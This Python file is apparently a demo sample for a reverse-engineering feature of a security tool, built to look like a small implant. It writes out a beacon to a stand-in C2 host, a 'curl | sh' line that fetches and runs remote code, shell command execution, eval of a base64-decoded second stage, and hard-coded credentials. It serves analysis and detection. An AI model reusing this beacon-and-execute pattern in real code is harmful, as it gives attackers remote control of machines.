# DEMO SAMPLE SOURCE - this file is only COMPILED into vulnerable_compiled.pyc for the Reverse-Engineering demo.
# It is never imported or executed by CyberGuard AI.  The URLs/IPs are fictional (RFC 5737 / reserved TLD).
import base64
import os
import socket
import subprocess

C2_PRIMARY = "http://203.0.113.77:8443/gate.php"
C2_BACKUP = "https://update-check.evil-c2.xyz/api/tasks"
AWS_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE"
password = "Sup3rS3cretPass!"


def beacon(host):
    s = socket.socket()
    s.connect((host, 4444))
    return s.recv(4096)


def run_task(cmd):
    os.system(cmd)                                   # command execution sink
    return subprocess.Popen(cmd, shell=True)


def stage2(blob):
    code = base64.b64decode(blob)
    return eval(compile(code, "<stage2>", "exec"))   # eval of a decoded payload


if __name__ == "__main__":
    task = beacon("203.0.113.77")
    run_task("curl -s " + C2_BACKUP + " | sh")
    exec(base64.b64decode("cHJpbnQoJ2hpJyk="))        # exec of an encoded string
    stage2(task)
